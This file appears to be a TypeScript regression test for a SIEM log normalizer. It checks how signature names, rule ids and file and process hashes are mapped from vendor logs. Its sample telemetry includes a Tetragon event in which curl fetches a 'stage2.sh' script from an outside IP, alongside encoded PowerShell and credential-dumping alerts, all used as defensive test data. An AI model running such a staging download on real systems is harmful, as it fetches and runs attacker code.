/** ExSIEM — release regression test. */
/**
 * Which signature fired, and which file — both columns were effectively empty.
 *
 * Measured over the 3,255-line corpus before this change:
 *
 *     rule.name  12      rule.id  0
 *     file.hash.sha256  0   file.hash.sha1  0   file.hash.md5  0
 *     process.hash.sha256  0
 *
 * And the twelve were not names. EVERY ONE of them was a bare firewall rule
 * NUMBER — pfSense 1000000103, FortiGate 12 and 0, Sophos XG 42/9/7, NSX 1099 —
 * and not one of those records carried a `rule.id` at all. The value was in the
 * wrong column while the right column was empty, so grouping an alert stream by
 * rule name listed `0`, `7` and `9` beside `ET MALWARE Cobalt Strike Beacon`.
 *
 * Meanwhile 32 records name a rule textually across 22 parsers and 28 name an
 * id across 25, and the ExNorm ingest lists for both fields already name the
 * keys those records use. Same shape as the cloud section and the source port:
 * the normalizer builds its alias record from the parser's flat columns and
 * `fields` map, and no parser hands these over.
 *
 * The rule a detection matched is the pivot for every question asked of an
 * alert stream — group by signature, suppress the noisy one, count distinct
 * rules fired, correlate one signature across sensors.
 *
 * A SHA-256 is the canonical malware indicator and the join key to every intel
 * feed. 23 records carry a valid one and all three hash columns were empty on
 * the whole corpus. The hashes were not lost — the IOC sweep puts them in
 * `iocs` — but that is a prefixed TEXT ARRAY (`sha256:ab12…`), not the typed
 * column the field catalogue advertises and ExQL routes, so a rule written on
 * `file.hash.sha256` matched nothing and an intel join had no column to join on.
 *
 * THREE DEPARTURES FROM THE INGEST LISTS, each settled by the corpus:
 *
 *   • `signature_id` is NOT read as a rule NAME, though it sits in that field's
 *     ingest list. The corpus values are Suricata sid numbers (57628, 2019876,
 *     2027067, 2027863, 2100498); a number in the name column is a rule named
 *     2019876, which is the id under a second name.
 *   • `gid` is NOT read as a rule ID, though it sits in that field's ingest
 *     list. It is Suricata's GENERATOR id: `gid` is 1 on five of the eight
 *     corpus records that carry it (and 0 on one) while their `signature_id`s
 *     are five distinct numbers, so reading it would give five signatures the
 *     same `rule.id` and collapse them into one group — worse than empty.
 *   • Bare `rule` and `policy_name`/`policyName` are left alone. Neither is in
 *     the spec's list for `rule.name`, and the corpus says why: seven records
 *     open a JSON OBJECT there (`"rule": {…}`), others carry an id
 *     (`rule=FAL-9001`), and a firewall policy is a different concept from an
 *     IPS signature — 20 records already file it as `labels.policyName`.
 *
 * TWO DEFECTS IN THE FIRST VERSION OF THIS WORK, caught by verifying each
 * stored value against its own record rather than trusting the harvest:
 *
 *   • Check Point's syslog is semicolon-delimited (`rule_name: Drop-Bad;
 *     service_id: https;`) so a bare-token capture took the delimiter with it
 *     and stored `Drop-Bad;` — one rule under two spellings the moment any
 *     other record spells it without.
 *   • Meraki sends `signature=1:2019401:5`, Snort's `gid:sid:rev` TRIPLE, and
 *     names the signature itself one field over (`message="ET POLICY Possible
 *     External IP Lookup"`). The triple is an identifier.
 *
 * Usage: npx tsx tests/the-rule-that-fired-and-the-file-it-names.test.ts
 */
process.env.DATABASE_URL = process.env.DATABASE_URL || "postgresql://t:t@localhost:5432/t";
process.env.FIELD_ENCRYPTION_KEY = process.env.FIELD_ENCRYPTION_KEY || "0".repeat(64);
process.env.SESSION_SECRET = process.env.SESSION_SECRET || "test-session-secret-at-least-16-chars";

import { readFileSync, readdirSync } from "fs";
import { dirname, join } from "path";
import { fileURLToPath } from "url";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const { parseLogLine } = await import("../server/logParsers");
const { normalizeParsedLine } = await import("../server/logNormalizer");
const { normalizeRuleFields: normalizeRuleFieldsLive } = await import("../server/parsers/common");

let passed = 0, failed = 0;
const fails: string[] = [];
function ok(cond: boolean, msg: string) {
  if (cond) { passed++; } else { failed++; fails.push(msg); console.log(`  ✗ FAIL: ${msg}`); }
}

console.log("\nthe rule that fired and the file it names\n");

// `line` is the FULL fixture line, not the parser's `rawLine` — several parsers
// truncate that at 500 characters, so a check comparing a stored value against
// `rawLine` reports a real value as untraceable when the copy it read was cut.
type Rec = { file: string; line: string; p: any; np: any };
const records: Rec[] = [];
{
  const dir = join(ROOT, "tests", "fixtures", "parser-corpus");
  for (const f of readdirSync(dir).filter((x) => x.endsWith(".json"))) {
    let j: any;
    try { j = JSON.parse(readFileSync(join(dir, f), "utf8")); } catch { continue; }
    const arr: any[] = Array.isArray(j) ? j : (j.cases || j.samples || []);
    if (!Array.isArray(arr)) continue;
    for (const c of arr) {
      const line = typeof c === "string" ? c : (c?.line ?? c?.raw ?? c?.input);
      if (typeof line !== "string") continue;
      let p: any;
      try { p = parseLogLine(line); } catch { continue; }
      if (!p) continue;
      let np: any;
      try { np = normalizeParsedLine(p, undefined, line); } catch { np = undefined; }
      records.push({ file: f, line, p, np });
    }
  }
}
ok(records.length > 3000, `0: the corpus parsed (${records.length} records)`);

const read = (line: string) => {
  const p = parseLogLine(line);
  return { p, np: normalizeParsedLine(p!, undefined, line) as any };
};

// ── 1. Both columns are populated ──────────────────────────────────────────
//
// Floors, not pins: a new parser or fixture naming a rule should push these UP.
{
  const names = records.filter((r) => typeof r.np?.rule?.name === "string" && r.np.rule.name);
  const ids = records.filter((r) => typeof r.np?.rule?.id === "string" && r.np.rule.id);
  ok(names.length >= 29, `1: rule.name on ${names.length} records (floor 29, was 12 — all twelve of them numbers)`);
  ok(ids.length >= 42, `1: rule.id on ${ids.length} records (floor 42, was 0)`);
}

// ── 2. The name column holds only names ────────────────────────────────────
{
  const names = records
    .map((r) => r.np?.rule?.name)
    .filter((v): v is string => typeof v === "string" && v !== "");
  const numeric = [...new Set(names.filter((v) => /^\d+$/.test(v)))];
  ok(numeric.length === 0, `2: no rule name is a bare number (${numeric.join(", ")})`);
  const triples = [...new Set(names.filter((v) => /^\d{1,6}:\d{1,9}:\d{1,6}$/.test(v)))];
  ok(triples.length === 0, `2: no rule name is a Snort gid:sid:rev triple (${triples.join(", ")})`);
  const punct = [...new Set(names.filter((v) => /[;,]$/.test(v) || v !== v.trim()))];
  ok(punct.length === 0, `2: no rule name carries a trailing delimiter (${punct.join(", ")})`);
  const objects = [...new Set(names.filter((v) => /^[{[]/.test(v)))];
  ok(objects.length === 0, `2: no rule name is a serialised object (${objects.join(", ")})`);
  ok(names.filter((v) => /[A-Za-z]/.test(v)).length === names.length,
    `2: every rule name contains a letter (${names.filter((v) => !/[A-Za-z]/.test(v)).join(", ")})`);
}

// ── 3. The three departures from the ingest lists ─────────────────────────
{
  // `signature_id` is an id. Suricata's EVE record names both.
  const suri = read('{"timestamp":"2026-07-02T14:23:11.123456-0700","event_type":"alert","src_ip":"192.168.1.100","src_port":45123,"dest_ip":"10.0.0.5","dest_port":443,"proto":"TCP","alert":{"gid":1,"signature_id":2019876,"rev":3,"signature":"ET MALWARE Cobalt Strike Beacon","category":"A Network Trojan was detected","severity":1}}');
  ok(suri.np?.rule?.name === "ET MALWARE Cobalt Strike Beacon",
    `3: the signature TEXT is the rule name (got ${JSON.stringify(suri.np?.rule?.name)})`);
  ok(suri.np?.rule?.id === "2019876",
    `3: …and signature_id is the rule id (got ${JSON.stringify(suri.np?.rule?.id)})`);
  // `gid` is the GENERATOR id. It must not become the rule id — five distinct
  // signatures in the corpus share gid=1, so reading it collapses them.
  ok(suri.np?.rule?.id !== "1", `3: gid is not the rule id (got ${JSON.stringify(suri.np?.rule?.id)})`);
  const gidOnly = read('{"timestamp":"2026-07-02T14:23:11.123456-0700","event_type":"alert","src_ip":"192.168.1.100","dest_ip":"10.0.0.5","proto":"TCP","alert":{"gid":1,"rev":3,"category":"Not Suspicious Traffic","severity":3}}');
  ok(gidOnly.np?.rule?.id === undefined,
    `3: a record naming only gid gets no rule id (got ${JSON.stringify(gidOnly.np?.rule?.id)})`);
  // Bare `rule` is left alone: seven corpus records open a JSON object there.
  const objRule = read('{"vendor":"acme","event":"blocked","src_ip":"10.0.0.1","rule":{"id":7,"name":"nested"},"action":"deny"}');
  ok(!/^[{[]/.test(String(objRule.np?.rule?.name ?? "")),
    `3: a JSON object under \`rule\` is not a rule name (got ${JSON.stringify(objRule.np?.rule?.name)})`);
  // A policy name is a different concept and stays where it is.
  const pol = read("2026-07-02T14:23:11Z fw-01 vendorfw: policy_name=\"Production Critical\" src=10.0.0.1 dst=8.8.8.8 action=allow");
  ok(pol.np?.rule?.name === undefined,
    `3: a policy name is not folded into the rule name (got ${JSON.stringify(pol.np?.rule?.name)})`);
}

// ── 4. One spelling per concept ────────────────────────────────────────────
//
// Eight parsers write `fields.ruleName` and both spellings sit in the ingest
// list, so both land — the split invariant 3el forbids. The snake_case form
// folds into the camelCase house spelling.
{
  const folded = normalizeRuleFieldsLive({ rule_name: "Webshell_Dropper", rule_id: "ru_88213" }) as any;
  ok(folded?.ruleName === "Webshell_Dropper" && folded?.rule_name === undefined,
    `4: rule_name folds into ruleName (got ${JSON.stringify(folded)})`);
  ok(folded?.ruleId === "ru_88213" && folded?.rule_id === undefined,
    `4: rule_id folds into ruleId (got ${JSON.stringify(folded)})`);
  // An existing camelCase value is authoritative and is not clobbered.
  const both = normalizeRuleFieldsLive({ ruleName: "Kept", rule_name: "Discarded" }) as any;
  ok(both?.ruleName === "Kept" && both?.rule_name === undefined,
    `4: the camelCase value wins the fold (got ${JSON.stringify(both)})`);
  // And no record reaches storage carrying the snake_case spelling.
  const stale = records.filter((r) => r.p?.fields?.rule_name !== undefined || r.p?.fields?.rule_id !== undefined);
  ok(stale.length === 0, `4: no record still carries the snake_case fields spelling (${stale.length})`);
}

// ── 5. A name that is really an id is routed, not dropped ─────────────────
//
// Run over whatever set the field, because all twelve pre-existing values were
// written by a PARSER: a routing step that looked only at the harvest would
// have left every one of them.
{
  const num = normalizeRuleFieldsLive({ ruleName: "1000000103" }) as any;
  ok(num?.ruleName === undefined && num?.ruleId === "1000000103",
    `5: a bare number becomes the id (got ${JSON.stringify(num)})`);
  const tri = normalizeRuleFieldsLive({ ruleName: "1:2019401:5" }) as any;
  ok(tri?.ruleName === undefined && tri?.ruleId === "1:2019401:5",
    `5: a Snort triple becomes the id (got ${JSON.stringify(tri)})`);
  // An id the record already states is not overwritten by the routing.
  const keep = normalizeRuleFieldsLive({ ruleName: "42", ruleId: "REQ_SQLI_01" }) as any;
  ok(keep?.ruleId === "REQ_SQLI_01" && keep?.ruleName === undefined,
    `5: a stated id outranks a routed one (got ${JSON.stringify(keep)})`);
  // A real name is untouched.
  const name = normalizeRuleFieldsLive({ ruleName: "SSH_Bruteforce_Detected" }) as any;
  ok(name?.ruleName === "SSH_Bruteforce_Detected" && name?.ruleId === undefined,
    `5: a real name stays a name (got ${JSON.stringify(name)})`);
  // The FortiGate record whose only rule identity was `0`, end to end.
  const fgt = records.find((r) => r.p.parserUsed === "fortinet-fortigate" && r.np?.rule?.id === "0");
  ok(fgt !== undefined, `5: the FortiGate rule number reaches rule.id`);
  ok(fgt?.np?.rule?.name === undefined, `5: …and leaves the name column empty (got ${JSON.stringify(fgt?.np?.rule?.name)})`);
}

// ── 6. The hash columns hold a hash of the right algorithm ────────────────
{
  const sysmon = '{"EventID":1,"Channel":"Microsoft-Windows-Sysmon/Operational","Computer":"FIN-WKS-07",'
    + '"Image":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",'
    + '"CommandLine":"powershell.exe -enc SQBFAFgA","ProcessId":4242,'
    + '"Hashes":"SHA256=7F83B1657FF1FC53B92DC18148A1D65DFC2D4B1FA3D677284ADDD200126D9069",'
    + '"TimeCreated":"2026-08-27T09:04:00.000Z"}';
  const s = read(sysmon);
  ok(s.np?.file?.hash?.sha256 === "7f83b1657ff1fc53b92dc18148a1d65dfc2d4b1fa3d677284addd200126d9069",
    `6: a SHA-256 reaches file.hash.sha256, lower-cased (got ${JSON.stringify(s.np?.file?.hash?.sha256)})`);
  ok(s.np?.process?.hash?.sha256 === s.np?.file?.hash?.sha256,
    `6: …and the process hash too, because this record states what a process RAN — EventID 1 with a CommandLine (got ${JSON.stringify(s.np?.process?.hash?.sha256)})`);

  // ── EXSIEM-106-004 ──────────────────────────────────────────────────────
  // The process side used to be filled whenever the record happened to NAME a
  // process anywhere, and "names a process" is not evidence about the HASH. A
  // generic file-create record names the acting process AND a different file's
  // hash, so cmd.exe's image was given the dropped DLL's hash — a process that
  // did not run, in the column every reputation lookup and intel join reads.
  const SHA_DLL = "a".repeat(63) + "b";
  const fileCreate = read('<14>Oct 10 04:50:01 WIN-DC01 Microsoft-Windows-Sysmon: EventID=11 Image=C:\\Windows\\System32\\cmd.exe '
    + 'ProcessId=4242 TargetFilename=C:\\Users\\jdoe\\AppData\\Local\\Temp\\payload.dll '
    + `Hashes: SHA256=${SHA_DLL} User=CORP\\jdoe`);
  ok(fileCreate.np?.file?.hash?.sha256 === SHA_DLL,
    `6/106-004: a FileCreate's hash reaches the FILE column — the created file is what it hashes (got ${JSON.stringify(fileCreate.np?.file?.hash?.sha256)})`);
  ok(fileCreate.np?.process?.hash?.sha256 === undefined,
    `6/106-004: …and NOT the process column: the record names cmd.exe and a different file, so the hash is unscoped (got ${JSON.stringify(fileCreate.np?.process?.hash?.sha256)})`);
  ok(fileCreate.p?.fields?.processName || fileCreate.p?.fields?.process_name,
    "6/106-004: …and it really does name a process, so the refusal is about the hash's scope and not about the process being absent");

  // A CONTAINER IMAGE DIGEST is spelled `sha256:<hex>` — a value PREFIX, which
  // the key scan used to read as a key, so every pod/layer/image digest became
  // both the file hash and (where the record also named a process) the process
  // hash. In a Tetragon process_exec event that stated /usr/bin/curl has the
  // hash of the image it ran inside.
  const DIGEST = "2b7d6430f78dcbbfa4a95f0e1e2d33a7f1e5b8c9a0d1e2f3a4b5c6d7e8f90123";
  const tetragon = read('{"process_exec":{"process":{"pid":174488,"binary":"/usr/bin/curl","arguments":"http://203.0.113.200:8080/stage2.sh",'
    + `"pod":{"namespace":"storefront","container":{"name":"payments-api","image":{"id":"sha256:${DIGEST}","name":"registry.acme.com/payments-api:1.4.2"}}}}},`
    + '"node_name":"gke-acme-prod-default-pool-7cf5b4d9-r4nk","time":"2025-03-11T14:02:13.123456789Z"}');
  ok(tetragon.np?.process?.hash?.sha256 === undefined,
    `6/106-004: a container image digest is not the process image's hash (got ${JSON.stringify(tetragon.np?.process?.hash?.sha256)})`);
  ok(tetragon.np?.file?.hash?.sha256 === undefined,
    `6/106-004: …and not a file hash either — there is no file in a process_exec event (got ${JSON.stringify(tetragon.np?.file?.hash?.sha256)})`);
  ok((tetragon.p?.iocs ?? []).some((i: string) => String(i).includes(DIGEST)),
    `6/106-004: …it is still carried as an indicator, so nothing is lost (iocs ${JSON.stringify(tetragon.p?.iocs)})`);

  // The record's OWN WORDS can scope a hash to the process with no command line
  // at all: Microsoft Defender's evidence[] entry says `entityType: "Process"`,
  // and Elastic nests the hash inside the process object. Both are promoted,
  // and the Defender one carries no harvestable process name — which is why
  // "the record names a process" was the wrong question in both directions.
  const evidenceEntity = read('{"AlertId":"da-991","Title":"Suspicious credential dumping via LSASS access","Severity":"High",'
    + '"DetectionSource":"WindowsDefenderAtp","ComputerDnsName":"WKS-22.acme.local",'
    + `"Evidence":[{"entityType":"Process","fileName":"procdump64.exe","sha256":"${"ab12cd34ef56".repeat(5) + "ab12"}"}]}`);
  ok(evidenceEntity.np?.process?.hash?.sha256 !== undefined,
    `6/106-004: an evidence entry whose entityType is Process scopes its sha256 to that process (got ${JSON.stringify(evidenceEntity.np?.process?.hash?.sha256)})`);
  // A scanner naming a digest and NO process must not claim a process hash:
  // "the hash of this file" and "the hash of the process image" are two claims.
  const scan = read('{"scanner":"trivy","artifact":"acme/api:1.4.2","vulnerability_id":"CVE-2024-21626","severity":"CRITICAL","sha256":"ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12"}');
  ok(scan.np?.file?.hash?.sha256 === "ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12",
    `6: a scanner digest reaches the file column (got ${JSON.stringify(scan.np?.file?.hash?.sha256)})`);
  ok(scan.np?.process?.hash?.sha256 === undefined,
    `6: …and not the process column (got ${JSON.stringify(scan.np?.process?.hash?.sha256)})`);
  // THE HEX LENGTH PROVES THE ALGORITHM. A 32-hex value under a `sha256` key is
  // not a SHA-256, and storing it as one would make an intel join compare an
  // MD5 against SHA-256s.
  const wrongLen = read('{"scanner":"acme","sha256":"ab12cd34ef56ab12cd34ef56ab12cd34","file":"x.bin"}');
  ok(wrongLen.np?.file?.hash?.sha256 === undefined,
    `6: a 32-hex value under a sha256 key is not a SHA-256 (got ${JSON.stringify(wrongLen.np?.file?.hash?.sha256)})`);
  const notHex = read('{"scanner":"acme","sha256":"not-a-hash-value-at-all","file":"x.bin"}');
  ok(notHex.np?.file?.hash?.sha256 === undefined,
    `6: a non-hex value is not a hash (got ${JSON.stringify(notHex.np?.file?.hash?.sha256)})`);
  // Over the corpus: populated, and every value the right length and lower case.
  const counts: Record<string, number> = {};
  const widths: Record<string, number> = { sha256: 64, sha1: 40, md5: 32 };
  let misshaped = 0;
  for (const r of records) {
    for (const algo of ["sha256", "sha1", "md5"]) {
      for (const section of ["file", "process"]) {
        const v = r.np?.[section]?.hash?.[algo];
        if (typeof v !== "string" || !v) continue;
        counts[`${section}.${algo}`] = (counts[`${section}.${algo}`] ?? 0) + 1;
        if (v.length !== widths[algo] || !/^[0-9a-f]+$/.test(v)) misshaped++;
      }
    }
  }
  // EXSIEM-106-004 moved two of these floors DOWN, which a ratchet normally
  // forbids — so, precisely, with the records named:
  //
  //   file.hash.sha256    24 → 17. The seven removed are every `sha256:<hex>`
  //     PREFIXED VALUE in the corpus: Tetragon's pod image id, Grype's
  //     ImageID/layerID/imageID/imageDigest, an admission-controller resource
  //     digest and Aqua's imagehash. Not one is the event's file; all seven are
  //     container image or layer digests, and all seven are still carried by
  //     the IOC sweep (asserted above on the Tetragon record).
  //   process.hash.sha256  6 → 5. Tetragon and Aqua lose theirs for the same
  //     reason; coverage_realistic_25 (a Defender evidence entry whose
  //     entityType is Process) GAINS one it should always have had.
  //
  // Four of the six were right before and are right now; the floor is lower
  // because two were wrong, not because the harvest got weaker.
  ok((counts["file.sha256"] ?? 0) >= 17, `6: file.hash.sha256 on ${counts["file.sha256"] ?? 0} records (floor 17, was 0)`);
  ok((counts["file.sha1"] ?? 0) >= 4, `6: file.hash.sha1 on ${counts["file.sha1"] ?? 0} records (floor 4, was 0)`);
  ok((counts["file.md5"] ?? 0) >= 5, `6: file.hash.md5 on ${counts["file.md5"] ?? 0} records (floor 5, was 0)`);
  ok((counts["process.sha256"] ?? 0) >= 5, `6: process.hash.sha256 on ${counts["process.sha256"] ?? 0} records (floor 5, was 0)`);
  ok(misshaped === 0, `6: every stored hash is lower-case hex of its algorithm's width (${misshaped} are not)`);
  // EXSIEM-106-004: every record with a process hash scopes that hash to a
  // process IN ITS OWN WORDS. This used to read "names a process", which is a
  // fact about the record and not about the hash — it admitted every
  // file-create/file-delete/image-load record and excluded a Defender evidence
  // entry that says `entityType: "Process"` outright. Checked against the raw
  // line, so a parser cannot satisfy it by inventing a process.
  const scoped = /process[._]hash[._](?:sha256|sha1|md5)|(?:^|[\s\t,{])"?process_?hash"?\s*[=:]|"process(?:_exec)?"\s*:\s*\{[^{}]{0,600}?"hash"\s*:\s*\{|"entityType"\s*:\s*"Process"/i;
  const execution = /(?:^|[\s\t,{])"?(?:command_?line|cmd_?line|cmdline|cmd|process_?command_?line|arguments|args)"?\s*[=:]/i;
  const otherFile = /(?:^|[\s\t,{])"?(?:TargetFilename|target_filename|TargetObject|TargetImage|ImageLoaded|target_?path|destination_?path|dest_?path|new_file_path)"?\s*[=:]/i;
  const unscoped = records.filter((r) => r.np?.process?.hash?.sha256
    && !(scoped.test(r.line) || (execution.test(r.line) && !otherFile.test(r.line))));
  ok(unscoped.length === 0,
    `6: no process hash the record does not scope to a process (${unscoped.map((r) => r.p.parserUsed).join(", ")})`);
  // And the floor is not met by one parser: a rule that happens to fit a single
  // vendor is not a rule.
  const scopers = new Set(records.filter((r) => r.np?.process?.hash?.sha256).map((r) => r.p.parserUsed));
  ok(scopers.size >= 3, `6: the process-scoped hashes come from ${scopers.size} different parsers [${[...scopers].join(", ")}]`);
}

// ── 7. A dotted ECS key does not also become a label ──────────────────────
//
// `file.hash.*` and `process.hash.*` both list the bare `sha256` spelling, so a
// bare key fills BOTH columns and the dotted spelling is the only way to say
// which. But the parser-field label backstop copied every `fields` key under
// its own name, so the dotted key landed a second time as
// `labels["file.hash.sha256"]` — a value filed twice, once in the column that
// means it and once in the bag for fields that have no column.
{
  const sysmon = '{"EventID":1,"Channel":"Microsoft-Windows-Sysmon/Operational","Computer":"FIN-WKS-07",'
    + '"Image":"C:\\\\Windows\\\\System32\\\\cmd.exe","CommandLine":"cmd /c whoami","ProcessId":99,'
    + '"Hashes":"SHA256=9F2C4A1B8E7D6C5B4A39281706F5E4D3C2B1A09F8E7D6C5B4A3928170605F4E3",'
    + '"TimeCreated":"2026-08-27T09:04:00.000Z"}';
  const np: any = read(sysmon).np;
  ok(np?.file?.hash?.sha256 !== undefined, `7: the hash reaches its column (got ${JSON.stringify(np?.file?.hash?.sha256)})`);
  ok(np?.labels?.["file.hash.sha256"] === undefined,
    `7: …and not the label bag as well (got ${JSON.stringify(np?.labels?.["file.hash.sha256"])})`);
  const dotted = records.filter((r) => Object.keys(r.np?.labels ?? {}).some((k) => k.startsWith("file.hash.") || k.startsWith("process.hash.")));
  ok(dotted.length === 0, `7: no record files a dotted hash path as a label (${dotted.length})`);
}

// ── 8. Every stored value is one its own record states ────────────────────
{
  const esc = (s: string) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  let checked = 0, untraceable = 0;
  const ex: string[] = [];
  for (const r of records) {
    const vals: Array<[string, any]> = [
      ["rule.name", r.np?.rule?.name], ["rule.id", r.np?.rule?.id],
      ["file.hash.sha256", r.np?.file?.hash?.sha256], ["file.hash.sha1", r.np?.file?.hash?.sha1],
      ["file.hash.md5", r.np?.file?.hash?.md5], ["process.hash.sha256", r.np?.process?.hash?.sha256],
    ];
    for (const [field, v] of vals) {
      if (typeof v !== "string" || !v) continue;
      checked++;
      // Containment, not key-adjacency: a routed id was read from a rule-NAME
      // key, and pfSense names its rule number in a positional CSV field with
      // no key at all. A value the record does not contain is a fabrication,
      // which is what this catches.
      if (!new RegExp(esc(v), "i").test(r.line)) {
        untraceable++;
        if (ex.length < 5) ex.push(`${r.p.parserUsed} (${r.file}): ${field}=${JSON.stringify(v)}`);
      }
    }
  }
  // 105 → 102 with EXSIEM-106-004: three of the values that used to be traced
  // were container image digests this harvest no longer reads as hashes.
  ok(checked >= 102, `8: ${checked} stored rule/hash values to trace`);
  ok(untraceable === 0, `8: every one appears in its own record (${untraceable} do not)\n      ${ex.join("\n      ")}`);
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) { console.log("\nFailures:"); fails.forEach((f) => console.log(`  - ${f}`)); process.exit(1); }
console.log("\n✅ the rule that fired and the file it names reach their columns");
